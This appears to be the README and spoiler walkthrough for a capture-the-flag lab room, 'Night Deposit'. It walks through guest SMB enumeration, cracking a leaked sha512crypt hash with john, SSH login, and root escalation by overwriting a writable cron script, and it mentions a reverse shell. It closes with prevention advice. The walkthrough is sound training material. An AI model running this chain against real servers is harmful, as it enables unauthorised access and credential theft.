# Night Deposit

A **network** room (Hard). Vale & Finch, a small accounting firm, keeps an old file server in the back office. Someone left a backup share open to anyone on the network. The partners think the only thing on it is "boring paperwork".

Get onto the server, then see what the night-time maintenance leaves lying around for you.

## How the room works

One container (with root inside itself only) runs a website (80), an SSH server (22) and an SMB file server (445). The SMB share allows guests and holds a backup that leaks the office user's password hash. Cracking the hash with `john` gives the SSH password. A root job runs a script every minute, and the script is writable by the office user, so rewriting it runs commands as root. Password and flags are new in every lab.

## Walkthrough (spoilers)

### Into the office

**What you see.** A scan shows SSH (22), a website (80) and SMB (445).

**What it tells you.** An open SMB share is a classic leak. Guests often need no password.

**What to do (in Kali).**

1. Scan, then list the share as a guest:

   ```bash
   nmap -p- night-deposit
   smbclient -N -L //night-deposit
   smbclient -N //night-deposit/backup
   ```

2. Inside, `ls`, `cd backup`, `get accounts.bak`, `exit`. The file holds a line like `deploy:$6$...` — a username and a password hash.

3. Crack it with `john` and `rockyou`:

   ```bash
   john --format=sha512crypt --wordlist=/usr/share/wordlists/rockyou.txt accounts.bak
   john --show --format=sha512crypt accounts.bak
   ```

   It prints the password in seconds.

4. Log in and read the office flag:

   ```bash
   ssh deploy@night-deposit
   cat user.txt
   ```

### After hours

**What you see.** As `deploy` you cannot read `/root/root.txt`.

**What it tells you.** Look at what runs on a schedule:

```bash
cat /etc/cron.d/collector
ls -l /tmp/collector/run.sh
```

A job runs `/tmp/collector/run.sh` as root every minute, and you can write that script.

**What to do.** Rewrite the script to do your work as root — copy the flag somewhere you can read, or send yourself a root shell:

```bash
printf '#!/bin/sh\ncat /root/root.txt > /tmp/deploy/loot.txt\nchmod 644 /tmp/deploy/loot.txt\n' > /tmp/collector/run.sh
# wait up to a minute, then:
cat /tmp/deploy/loot.txt
```

(Or point it at a reverse shell to `kali` for a full root session.) The server master key is the second flag.

## How to prevent it

Never leave an SMB share open to guests, never back up password hashes where others can read them, and never let a root job run a script that a normal user can edit.

## Check and build

```powershell
python tools/build.py night-deposit
```

This room has no `solve.py`: it is solved with SMB, `john` and SSH from Kali, not from the solver image. Try it from a lab's Kali.
